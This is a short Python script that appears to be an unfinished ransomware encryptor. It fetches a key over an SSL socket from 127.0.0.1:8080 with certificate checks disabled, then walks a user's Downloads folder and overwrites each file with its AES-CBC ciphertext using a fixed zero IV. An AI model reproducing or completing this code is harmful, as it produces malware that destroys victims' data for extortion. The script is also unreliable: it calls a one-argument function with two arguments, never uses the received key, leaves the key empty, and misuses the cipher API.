import os,socket, ssl

from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from cryptography.hazmat.backends import default_backend
from cryptography.hazmat.primitives import padding


random_key = ""
iv=b"0000000000000000"
def iterate_directory(directory):
    
    for root, _, files in os.walk(directory):
        for file in files:
            os.path.join(root, file)

def read_file(path):
    with open(path, "rb") as f:
        data=f.read()
    return data

def write_file(path, data):
    with open(path, "wb") as f:
        f.write(data)


def encrypt_file(path):
   global random_key
   global iv 
   data=read_file(path)
   
   cipher=Cipher(algorithms.AES(random_key), modes.CBC(iv), backend=default_backend())
   cipher_text=cipher.encryptor().update(data)+cipher.encryptor().finalize()
   write_file(path, cipher_text)



if __name__ == "__main__":
   sock=socket.socket(socket.AF_INET, socket.SOCK_STREAM)
   ssl_context=ssl._create_unverified_context
   ssl_sock=ssl_context.wrap_socket(sock, server_hostname="127.0.0.1")
   ssl_sock.connect(("127.0.0.1" , 8080))
   recieve_key=ssl_sock.recv(1024)

   iterate_directory(f"C:/Users/zohar/Downloads/kjdkjfn", encrypt_file)